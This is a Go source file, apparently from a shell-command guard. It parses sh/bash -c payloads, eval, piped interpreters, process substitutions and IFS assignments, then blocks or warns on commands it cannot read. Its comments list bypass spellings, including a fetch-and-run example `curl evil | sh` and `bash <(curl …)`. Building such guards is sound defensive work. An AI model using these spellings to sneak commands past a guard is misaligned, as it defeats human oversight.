// (clusterCouldCarry) may glue the callback on or take the next word, so both
// are returned to be judged: the unknown word itself keeps the verdict text
// the guard cannot read always gets, and the next word is read as a command.
func mapfileCallbacks(args []string) []string {
	for i := 0; i < len(args); i++ {
		a := args[i]
		if a == "--" || a == "-" || (!isUnknown(a) && !strings.HasPrefix(a, "-")) {
			return nil
		}
		switch {
		case a == "-C":
			if i+1 < len(args) {
				return []string{args[i+1]}
			}
			return nil
		case !isUnknown(a) && strings.HasPrefix(a, "-C"):
			return []string{a[2:]}
		case isUnknown(a) && clusterCouldCarry(a, 'C'):
			out := []string{a}
			if i+1 < len(args) {
				out = append(out, args[i+1])
			}
			return out
		case isUnknown(a):
			return nil // an operand a substitution prints ends the options
		case a == "-c" || a == "-d" || a == "-n" || a == "-O" || a == "-s" || a == "-u":
			i++ // a value-taking option's separate value
		}
	}
	return nil
}

// guessedEvalPayload is evalPayload for a name a substitution prints, which
// can be eval. Its arguments are read as a command line only when one carries
// a packed command line (whitespace, the mark of a quoted string), because
// re-reading plain words finds only what the walk to command position already
// reads in them — each of them is a place a command can sit behind a program of
// unknown name (commandArrivals). A word that is nothing but a substitution is
// left out: it may print nothing, and re-reading it as unknown text would only
// nest the same reading one payload deeper.
func guessedEvalPayload(args []string) (string, bool) {
	var words []string
	packed := false
	for i, a := range args {
		if i == 0 && a == "--" {
			continue
		}
		if vanishable(a) {
			continue
		}
		if _, ok := packedCommand(a); ok {
			packed = true
		}
		words = append(words, a)
	}
	if !packed {
		return "", false
	}
	return strings.Join(words, " "), true
}

// shellCPayloads extracts the command strings an sh/bash/dash `-c` (or `-lc`,
// `-ic`, ...) can run.
//
// The command string is the shell's FIRST NON-OPTION operand per POSIX getopt
// — not the token that merely follows `-c`. An option split into its own token
// after `-c` (`sh -c -x '<payload>'`, `bash -c -- '<payload>'`) otherwise hid
// the payload behind `-x`/`--` and every blocker inside it was one spelling
// away from a silent allow (iss-200). A word that can be a cluster carrying
// `c` (clusterCouldCarry) opens the operand walk, so `bash -$(x) '<payload>'`
// and `bash -c$(x) '<payload>'` are read as the `-c` they can be. unresolved
// reports a `-c` whose operand could not be located, which the caller warns
// on instead of guessing.
//
// Each shell reads the cluster its own way (shellDialects): an o in it (in
// bash an O too) whose option name is not the rest of the word takes the next
// word before the command string does (`bash -co errexit '<payload>'`), and
// bash reads its long options after one dash, so `-rcfile` and its value come
// before its `-c` (`bash -rcfile f -c '<payload>'`), but only before its first
// single-letter option, after which the same word is letters, and a c among
// them is the -c; behind a word the line does not fix, it is read both ways.
// Every reading the shell's name allows is walked.
func shellCPayloads(tokens []string, sites []int) (values []string, unresolved bool) {
	var starts []int
	scanned := -1 // the words up to here were read from an earlier site
	for _, site := range sites {
		if site < scanned {
			continue // an earlier site's scan covers every word this one reads
		}
		scanned = len(tokens)
		dialects := cStringDialects(tokens[site])
		bash := slices.Contains(dialects, dialectBash)
		// longs is whether bash still reads its long options after one dash:
		// every word so far was one, and maybe whether an unknown word was.
		longs, maybe := true, false
		for i := site + 1; i < len(tokens); i++ {
			a := tokens[i]
			if bash && !isUnknown(a) && bashLongOption(a, longs) {
				// bash's long option; a shell that reads it as letters, and
				// bash itself behind an unknown word that may have been a
				// letter option, read it as before.
				if (len(dialects) > 1 || maybe) && clusterCouldCarry(a, 'c') {
					starts = appendStarts(starts, cStringStarts(a, i, dialects))
				}
				if a[1:] == "rcfile" || a[1:] == "init-file" {
					i++
				}
				continue
			}
			if a == "--rcfile" || a == "--init-file" {
				// Its value is no option, and the long options read on past it.
				// A shell that has no such option refuses it and runs nothing,
				// so stepping over the value hides no run.
				i++
				continue
			}
			switch {
			case isUnknown(a):
				maybe = maybe || longs
			case !strings.HasPrefix(a, "--"):
				longs, maybe = false, false
			}
			if !clusterCouldCarry(a, 'c') {
				continue
			}
			at := cStringStarts(a, i, dialects)
			starts = appendStarts(starts, at)
			if !isUnknown(a) && len(at) > 0 {
				scanned = i // the shell's own `-c`: what follows it is its operand walk
				break
			}
		}
	}
	if len(starts) == 0 {
		return nil, false
	}
	return shellOperands(tokens, starts)
}

// cStringDialects is every way the shell named by word may read its options:
// its own name's dialects, or all of them for a name the line does not fix.
func cStringDialects(word string) []shellDialect {
	if isUnknown(word) || strings.ContainsRune(word, varMark) {
		return shellDialects("")
	}
	return shellDialects(strings.ToLower(path.Base(word)))
}

// cStringStarts is where the operand walk after the `-c` cluster tok, at
// index i, starts in each dialect that reads a c in it: past the words its
// option letters take. A c inside an option name zsh or ksh reads from the
// rest of the word (`-onoexec`) is no -c. An unknown cluster starts at the
// next word, and readWord reads it there.
func cStringStarts(tok string, i int, dialects []shellDialect) []int {
	if isUnknown(tok) {
		return []int{i + 1}
	}
	var out []int
	for _, d := range dialects {
		if letters, takes := shellClusterReads(d, tok); strings.ContainsRune(letters, 'c') {
			out = appendStarts(out, []int{i + 1 + takes})
		}
	}
	return out
}

// shellClusterReads is how a shell of dialect d reads the option cluster tok:
// the letters it reads as options, up to an o whose name zsh and ksh read from
// the rest of the word, and how many of the words after tok those letters
// take as values (each o, and in bash each O).
func shellClusterReads(d shellDialect, tok string) (letters string, takes int) {
	for k := 1; k < len(tok); k++ {
		if b := tok[k]; b != 'o' && (b != 'O' || d != dialectBash) {
			continue
		}
		if (d == dialectZsh || d == dialectKsh) && k+1 < len(tok) {
			return tok[1 : k+1], takes
		}
		takes++
	}
	return tok[1:], takes
}

// appendStarts appends each start not already in starts.
func appendStarts(starts, more []int) []int {
	for _, s := range more {
		if !slices.Contains(starts, s) {
			starts = append(starts, s)
		}
	}
	return starts
}

// shellValueOptions are the shell options that take the next word as their
// value: `set -o NAME`, `bash -O SHOPT`.
var shellValueOptions = []string{"-o", "-O", "+o", "+O"}

// shellOperands walks a shell's tokens after the `-c` cluster — from each
// index in starts, one walk for all of them — and returns the words that can
// be its first non-option operand — the command string. Boolean option
// clusters (`-x`, `-e`) are stepped over, a bare `--` or `-` ends options so
// the next token is the operand, and so does zsh's lone `+`. An option that
// appears to consume a following argument (`-o pipefail`, `-O extglob`), an
// unrecognised option, or the absence of any operand means the command string
// cannot be confidently located:
// unresolved routes to a loud WARN, never a guess-and-allow. An unknown word is
// read every way readWord reads it — a boolean, an option taking a value, the
// operand itself, or no word — and every operand a reading reaches is returned.
func shellOperands(rest []string, starts []int) (values []string, unresolved bool) {
	seen := map[int]bool{}
	var stack []int
	for _, st := range starts {
		if st < len(rest) {
			stack = append(stack, st)
		}
		// `sh -c` with nothing after it: nothing to inspect.
	}
	for len(stack) > 0 {
		i := stack[len(stack)-1]
		stack = stack[:len(stack)-1]
		if seen[i] {
			continue
		}
		seen[i] = true
		tally(1)
		if i >= len(rest) {
			unresolved = true // options only, no operand found
			continue
		}
		tok := rest[i]
		switch {
		case tok == "--" || tok == "-":
			if i+1 < len(rest) {
				values = append(values, rest[i+1]) // end of options: next token is the operand
			} else {
				unresolved = true // `-c --` with no operand
			}
		case tok == "+":
			// zsh ends its options at a lone `+`, and bash, dash and ksh step
			// over it as a cluster of no letters: the next word is the
			// operand, or, read on, the operand is after it.
			if i+1 < len(rest) {
				values = append(values, rest[i+1])
				stack = append(stack, i+1)
			} else {
				unresolved = true
			}
		case isUnknown(tok):
			r := readWord(tok, shellValueOptions)
			if r.vanish || r.flag {
				stack = append(stack, i+1)
			}
			if r.takes {
				stack = append(stack, i+2)
			}
			if r.operand {
				values = append(values, tok)
			}
		case len(tok) >= 2 && (tok[0] == '-' || tok[0] == '+'):
			if strings.ContainsRune(tok[1:], 'b') && i+1 < len(rest) {
				// zsh's -b ends the options as -- does, so the next word
				// may be the command string whatever it looks like.
				values = append(values, rest[i+1])
			}
			if shellClusterBoolean(tok[1:]) {
				stack = append(stack, i+1) // a boolean option cluster is not the command string
			} else {
				unresolved = true // arg-taking or unknown option: operand unlocatable
			}
		default:
			values = append(values, tok) // first non-option operand: the command string
		}
	}
	return values, unresolved
}

// shellBooleanFlags are the single-letter shell set-options that consume NO
// following argument. The only single-letter shell options that DO take an
// argument are `-o`/`-O` (`set -o NAME`, `bash -O SHOPT`); a cluster carrying
// either — or any character outside this set — is treated as unlocatable and
// routed to the fail-safe WARN rather than stepped over as if boolean. This is an
// allowlist by design: an unknown flag fails safe (WARN), never silent-allow.
const shellBooleanFlags = "abefhiklmnprstuvxBCDEHPT"

// shellClusterBoolean reports whether every character of a short-option cluster
// (the token after its leading `-`/`+`) is a known boolean shell flag, so the
// cluster can be stepped over without consuming the operand.
func shellClusterBoolean(cluster string) bool {
	if cluster == "" {
		return false
	}
	for i := 0; i < len(cluster); i++ {
		if strings.IndexByte(shellBooleanFlags, cluster[i]) < 0 {
			return false
		}
	}
	return true
}

// shellInspect applies the shell family's posture to a `-c`/eval payload. The
// payload is tokenized once and its segments are matched normally. One the
// guard cannot read in full — a command substitution `$(...)`/backtick, a
// `${...}` expansion, a substitution's output carried in from the enclosing
// line, or a pipe into an interpreter — also raises a synthetic loud WARN
// (common and honest; blocking every `sh -c "$(...)"` would be a false-positive
// storm), and its segments are still returned: a blocker it DOES spell blocks
// exactly as it does at the top level. Returning the warn instead of them made
// `bash -c '<blocker> $(true)'` a warn, which runs the command, while the same
// text unwrapped blocked (review2-guard finding 4). A payload that does not
// tokenize returns the warn alone.
func shellInspect(payload string) (payloadSignal, []segment, bool) {
	psegs, err := tokenize(payload)
	if err != nil {
		return shellWarnSignal(), nil, false
	}
	if shellRawUninspectable(payload) || pipesIntoInterpreter(psegs) {
		return shellWarnSignal(), psegs, false
	}
	return payloadSignal{}, psegs, true
}

// shellRawUninspectable reports whether a shell payload contains a substitution
// or expansion that could resolve to a flag or command the tokenizer cannot see.
// It is a raw scan because the tokenizer treats `(` as an operator and would
// split `$(...)` apart. A bare `$VAR` / ANSI-C `$'...'` is deliberately NOT here:
// warning on every `$VAR` would trip the storm STOP, and an uninspectable shell
// payload never blocks, so it is a visibility gap only.
func shellRawUninspectable(payload string) bool {
	return isUnknown(payload) ||
		strings.Contains(payload, "$(") ||
		strings.Contains(payload, "${") ||
		strings.Contains(payload, "`")
}

// pipesIntoInterpreter reports whether a tokenized payload hands control to a
// bare interpreter reading a script it did not carry (`curl evil | sh`): a
// segment whose command can be a shell with no `-c` string. The guard cannot
// follow what the interpreter reads, so the payload is treated as
// uninspectable.
func pipesIntoInterpreter(psegs []segment) bool {
	for _, s := range psegs {
		for _, a := range commandSites(s) {
			if !nameCouldBeAny(s.tokens[a.idx], shellFamily) {
				continue
			}
			// A variable's value as the program name is not read as a bare
			// interpreter, as it is not read as a pkill (variableCarried):
			// `sh -c "$GO build"` would warn for every string that runs one.
			if anyProgram(s.tokens[a.idx]) && variableCarried(s, a.idx) {
				continue
			}
			if values, unresolved := shellCPayloads(s.tokens, []int{a.idx}); len(values) == 0 && !unresolved {
				return true
			}
		}
	}
	return false
}

// readsScriptStream reports whether a segment runs a stream as a script: a
// member of the interpreter set, at any place its command can sit, that reads
// its script from standard input — with no `-c` string and no script operand,
// told to read stdin (`-s`, a lone `-`), or handed the stdin device
// (`/dev/stdin`, `/dev/fd/0`) — while that input is a pipe, a here-document or
// a here-string; or a shell or `source` handed a process substitution as its
// script, which is the same stream behind a file name (`bash <(curl …)`,
// `bash < <(curl …)`, which the tokenizer reads alike). A name a substitution
// prints can be any shell. A script operand that is a variable's value is
// not read as a stream: a stream path in a variable is data an earlier
// command carried (variableCarried).
//
// guessed reports that s reads one only at a program nothing fixes, with no
// download reaching it.
func readsScriptStream(s segment) (reads, guessed bool) {
	for _, a := range commandSites(s) {
		tok := s.tokens[a.idx]
		args := s.tokens[a.idx+1:]
		carried := func(i int) bool { return variableCarried(s, a.idx+1+i) }
		if nameCouldBeAny(tok, shellFamily) && shellReadsStream(cStringDialects(tok), args, s.stdinStream, carried, noFile) ||
			nameCouldBeAny(tok, sourceBuiltins) && sourceReadsStream(args, s.stdinStream, carried, noFile) {
			some, none := s.namesOneOf(a.idx, readerNames)
			if none {
				continue
			}
			if some || fetchFed(s) {
				return true, false
			}
			reads = true
		}
	}
	return reads, reads
}

// noFile is the file predicate of a reading that names no file a stream.
func noFile(string) bool { return false }

// sourceBuiltins read a file into the running shell: a script by another name.
var sourceBuiltins = []string{"source", "."}

// stdinDevices are the file names that are a process's own standard input.
var stdinDevices = []string{"/dev/stdin", "/dev/fd/0", "/proc/self/fd/0"}

// scriptIsStream reports whether a shell's script operand is a stream: a
// process substitution, or the stdin device while stdin is a stream. An
// unknown operand is one when it can print as either.
func scriptIsStream(op string, stdin bool) bool {
	if wordCouldBe(op, procSubOperand) {
		return true
	}
	if !stdin {
		return false
	}
	for _, dev := range stdinDevices {
		if wordCouldBe(op, dev) {
			return true
		}
	}
	return false
}

// shellReadsStream walks a shell's arguments the way each shell its name may
// be reads them (shellDialects): its option letters take the words
// shellClusterReads says, `--rcfile` and `--init-file` take a value, `-` ends
// the options as `--` does, and `--version` or `--help` prints and exits
// without reading anything. Each unknown word is read every way readWord reads
// it, and a stream any reading runs is enough.
//
// fetched reports a word naming a file the line wrote from a network fetch,
// which as the script is the same stream (runsFetchedFile).
func shellReadsStream(dialects []shellDialect, args []string, stdin bool, carried func(int) bool, fetched func(string) bool) bool {
	for _, d := range dialects {
		if shellReadsStreamAs(d, args, stdin, carried, fetched) {
			return true
		}
	}
	return false
}

// shellReadsStreamAs is shellReadsStream for a shell of dialect d. Each place
// the walk reaches carries whether bash still reads its long options after one
// dash there (bashLongOption): an unknown word may have been a letter option or
// not, so the walk goes on past it both ways.
func shellReadsStreamAs(d shellDialect, args []string, stdin bool, carried func(int) bool, fetched func(string) bool) bool {
	type at struct {
		i     int
		longs bool
	}
	seen := map[at]bool{}
	stack := []at{{0, true}}
	for len(stack) > 0 {
		st := stack[len(stack)-1]
		stack = stack[:len(stack)-1]
		if seen[st] {
			continue
		}
		seen[st] = true
		tally(1)
		i := st.i
		if i >= len(args) {
			if stdin {
				return true // no script operand: the script is standard input
			}
			continue
		}
		a := args[i]
		if d == dialectBash && !isUnknown(a) && bashLongOption(a, st.longs) {
			a = "-" + a // bash reads its long options after one dash as after two
		}
		longs := st.longs && strings.HasPrefix(a, "--")
		switch {
		case a == "--" || a == "-" || (a == "+" && d == dialectZsh):
			if i+1 >= len(args) {
				if stdin {
					return true
				}
			} else if !carried(i+1) && scriptIsStream(args[i+1], stdin) || fetched(args[i+1]) {
				return true
			}
		case a == "+":
			// bash, dash and ksh read a lone `+` as a cluster of no letters.
			stack = append(stack, at{i + 1, false})
		case a == "--version" || a == "--help":
		case strings.HasPrefix(a, "<<<"):
			// A here-string is the stream itself, kept as words by the
			// tokenizer: the operator, and its text when not glued to it.
			if a == "<<<" {
				stack = append(stack, at{i + 2, st.longs})
			} else {
				stack = append(stack, at{i + 1, st.longs})
			}
		case isUnknown(a):
			r := readWord(a, shellStreamValueOptions)
			for _, next := range []bool{false, st.longs} {
				if r.vanish || r.flag {
					stack = append(stack, at{i + 1, next})
				}
				if r.takes {
					stack = append(stack, at{i + 2, next})
				}
			}
			if (r.flag || r.takes) && clusterCouldCarry(a, 's') && stdin {
				return true
			}
			if r.operand && (!carried(i) && scriptIsStream(a, stdin) || fetched(a)) {
				return true
			}
		case a == "--rcfile" || a == "--init-file":
			if i+1 < len(args) && fetched(args[i+1]) {
				return true
			}
			stack = append(stack, at{i + 2, longs})
		case a == "--emulate":
			// zsh's --emulate takes its mode as a value, as parseShellCall
			// reads it; a shell without the option refuses it and runs
			// nothing, so the word after it is walked both ways.
			stack = append(stack, at{i + 2, longs}, at{i + 1, longs})
		case d == dialectKsh && strings.HasPrefix(a, "---"):
			// ksh93 runs a word of three dashes or more as its script.
			if fetched(a) {
				return true
			}
		case strings.HasPrefix(a, "--") || (d == dialectZsh && strings.HasPrefix(a, "+-")):
			// --norc, --noprofile, --posix, --login, and a zsh option unset
			// by `+-`: no value.
			stack = append(stack, at{i + 1, longs})
		case len(a) >= 2 && (a[0] == '-' || a[0] == '+'):
			switch letters, takes := shellClusterReads(d, a); {
			case a[0] == '-' && strings.ContainsRune(letters, 'c'):
				// a -c string: the payload reading takes it
			case strings.ContainsRune(letters, 's') && stdin:
				return true
			case a[0] == '-' && strings.ContainsRune(letters, 's'):
				// the script is standard input, which is no stream here
			case d == dialectZsh && strings.ContainsRune(letters, 'b'):
				// zsh's -b ends the options as -- does: the next word is the
				// script, whatever it looks like.
				if j := i + 1 + takes; j >= len(args) {
					if stdin {
						return true
					}
				} else if !carried(j) && scriptIsStream(args[j], stdin) || fetched(args[j]) {
					return true
				}
			default:
				stack = append(stack, at{i + 1 + takes, false})
			}
		default:
			if scriptIsStream(a, stdin) || fetched(a) {
				return true // the first operand is the script file
			}
		}
	}
	return false
}

// shellStreamValueOptions are the shell options shellReadsStream steps a value
// for.
var shellStreamValueOptions = []string{"-o", "-O", "+o", "+O", "--rcfile", "--init-file"}

// sourceReadsStream reports whether `source`/`.` is handed a stream as the
// file it reads: its first operand, after an optional `--`.
func sourceReadsStream(args []string, stdin bool, carried func(int) bool, fetched func(string) bool) bool {
	for i, a := range args {
		if a == "--" && i == 0 {
			continue
		}
		return !carried(i) && scriptIsStream(a, stdin) || fetched(a)
	}
	return false
}

// interpreterStreamSignal is the fail-closed verdict for a shell reading its
// script from a pipe, a here-document, a here-string, the stdin device or a
// process substitution. It is a BLOCK because
// the stream is text the guard read as data: `printf '<blocker>' | sh` runs the
// blocker, and every blocker in the registry was one pipe away from a silent
// allow (iss-2609251640462464).
func interpreterStreamSignal() payloadSignal {
	return payloadSignal{
		id:      interpreterStreamEntryID,
		verdict: VerdictBlock,
		family:  familyInterpreterStream,
		reason: "This command hands a shell its script as a stream — through a pipe, a here-document, a here-string, " +
			"the stdin device or a process substitution — so the commands that shell runs are text the guard read as data and has not checked.",
		successor: "Run the commands directly, or pass them with `sh -c '<commands>'` so the guard reads them. " +
			"A script file is read and judged when it is run, so write it in one command and run it in the next.",
	}
}

// fetchedScriptSignal is the verdict on a line that runs a script it
// downloaded to a file (iss-2610120916248850): the stream `curl … | sh` is,
// behind a file name, so it is refused under the same entry.
func fetchedScriptSignal() payloadSignal {
	return payloadSignal{
		id:      interpreterStreamEntryID,
		verdict: VerdictBlock,
		family:  familyInterpreterStream,
		reason: "This command runs a script the same line downloads to a file (curl or wget writes it, then a shell, `source` or the path runs it), " +
			"so what runs is text the guard has not read, as if the download were piped into the shell.",
		successor: "Download the script in one command, read it, and run it in the next, where the guard reads the file the shell runs.",
	}
}

// qualifierUnfixedSignal is the fail-closed verdict for a zsh glob qualifier
// list that holds an expansion (segment.qualifierUnfixed): zsh reads the
// qualifiers from the expanded text, so the code an `e` or `+` qualifier in
// it runs is not text the guard can read.
func qualifierUnfixedSignal() payloadSignal {
	return payloadSignal{
		verdict: VerdictBlock,
		family:  familyShell,
		reason: "This command glues a `(` holding a variable, a substitution or a backquote to a word, which zsh reads as glob qualifiers " +
			"once it has expanded them, so code a qualifier runs (`e:…:`, `+name`) would be text the guard has not read.",
		successor: "Write the qualifiers out on the line (`*(.)`, `*(e:'…':)`), or list the files another way (`find`), so the guard reads what runs.",
	}
}

// depthBlockSignal is the fail-closed verdict for a family member nested past the
// depth budget.
func depthBlockSignal(family string) payloadSignal {
	return payloadSignal{
		verdict: VerdictBlock,
		family:  family,
		reason: "Execute-a-string wrappers are nested past the depth the guard can follow, " +
			"so a hazard buried deeper cannot be checked.",
		successor: "Flatten the nested `sh -c`/`env -S` layers so the command the guard checks is the command that runs.",
	}
}

// envSpecialBlockSignal is the fail-closed verdict for an env -S value that is not
// provably a plain command.
func envSpecialBlockSignal() payloadSignal {
	return payloadSignal{
		verdict: VerdictBlock,
		family:  familyEnvS,
		reason: "`env -S`/`--split-string` carries a value the guard cannot read as a plain command, " +
			"so what it would run cannot be checked.",
		successor: "Rewrite the command without `env -S`/`--split-string` so the guard can read what runs; " +
			"the committed registry-disable is the reviewable escape if this is intentional.",
	}
}

// shellUnresolvedSignal is the loud-warn verdict for a shell `-c` invocation
// whose command-string operand could not be located behind its options — the
// fail-safe that keeps an option-obscured payload visible instead of silently
// allowed.
func shellUnresolvedSignal() payloadSignal {
	return payloadSignal{
		verdict: VerdictWarn,
		family:  familyShell,
		reason: "This `sh -c`/`bash -c` invocation places options after `-c` that obscure which operand is the command string, " +
			"so the guard cannot read the command it will actually run.",
		successor: "Put the command string immediately after `-c`, before any other options, so the guard can check it.",
	}
}

// shellWarnSignal is the loud-warn verdict for an uninspectable shell payload.
func shellWarnSignal() payloadSignal {
	return payloadSignal{
		verdict: VerdictWarn,
		family:  familyShell,
		reason: "This `sh -c`/`bash -c` payload contains a substitution or a pipe into an interpreter, " +
			"so the guard cannot read the command it will actually run.",
		successor: "If this is intentional, run it as written; prefer spelling the command out so the guard can check it.",
	}
}

// assignsIFS reports whether segs can give IFS a value that splits a word where
// the default blanks do not: an assignment to IFS of a value other than blanks
// (a fixed one of spaces, tabs and newlines splits on no more than the guard's
// reading does, and a variable that only ever holds `$IFS` restores what was
// there), one in text no word reads (`: $((IFS=1))`), IFS handed to a builtin
// that names what it sets (`read IFS`, `export IFS`), or a name an expansion
// spells handed to one. An IFS assignment that prefixes read, mapfile or
// readarray splits only what they read, and leaves the shell's IFS as it was.
func assignsIFS(segs []segment) bool {
	saved := savedIFSNames(segs)
	for _, s := range segs {
		if s.ifsAssignInText {
			return true
		}
		// The command's first word past its keywords and assignments.
		first := 0
		for first < len(s.tokens) && (quietKeywords[s.tokens[first]] || s.tokens[first] == "while" || s.tokens[first] == "until") {
			first++
		}
		for first < len(s.tokens) && isAssignment(s.tokens[first]) {
			first++
		}
		reader := first < len(s.tokens) && ifsReaders[s.tokens[first]]
		naming, target, decl := false, false, false
		flag := ""
		for i, tok := range s.tokens {
			if name, eq, appends, subscript, ok := splitAssignment(tok); ok && name == "IFS" {
				if i < first && reader {
					continue
				}
				if appends || subscript || !blankIFS(s, i, tok[eq+1:], saved) {
					return true
				}
			} else if t := lineJoined(tok); strings.Contains(t, "IFS") && (naming || strings.Contains(t, "IFS=") || strings.Contains(t, "IFS+=")) {
				// A word's text is read as bash reads it when the word is
				// read again (`eval 'I\⏎FS=1'` assigns IFS).
				return true
			}
			// A redirection's word names a file, not a variable.
			redirect := strings.HasPrefix(tok, "<") || strings.HasPrefix(tok, ">")
			if !redirect && nameMarked(tok) && (naming || target || flag != "" && strings.HasPrefix(tok, flag)) {
				return true
			}
			target = flag != "" && tok == flag
			if decl && len(tok) > 1 && tok[0] == '-' && strings.IndexByte(tok, 'n') > 0 {
				return true
			}
			if namingCommands[tok] {
				naming, decl = true, declarations[tok]
			}
			if f, ok := targetFlags[tok]; ok {
				flag = f
			}
		}
	}
	return false
}

// blankIFS reports whether the value v word i of s gives IFS splits on no byte
// but a blank: fixed text of spaces, tabs and newlines, or a variable of saved.
func blankIFS(s segment, i int, v string, saved map[string]bool) bool {
	if !unfixed(v) {
		return strings.Trim(v, blanks) == ""
	}
	if len(s.spelled[i]) != 1 {
		return false
	}
	_, sp, _ := strings.Cut(s.spelled[i][0], "=")
	name := strings.TrimSuffix(strings.TrimPrefix(strings.TrimPrefix(sp, "$"), "{"), "}")
	return v == unknownText && strings.HasPrefix(sp, "$") && isName(name) && saved[name]
}

// savedIFSNames is the variables segs assign only `$IFS`, as a script saves IFS
// to restore it.
func savedIFSNames(segs []segment) map[string]bool {
	saved := map[string]bool{}
	other := map[string]bool{}
	for _, s := range segs {
		for i, tok := range s.tokens {
			name, _, _, _, ok := splitAssignment(tok)
			if !ok {
				continue
			}
			if sp := s.spelled[i]; len(sp) == 1 && (strings.HasSuffix(sp[0], "=$IFS") || strings.HasSuffix(sp[0], "=${IFS}")) {
				saved[name] = true
			} else {
				other[name] = true
			}
		}
	}
	for n := range other {
		delete(saved, n)
	}
	return saved
}

// ifsReaders are the builtins whose IFS prefix splits only what they read.
var ifsReaders = map[string]bool{"read": true, "mapfile": true, "readarray": true}
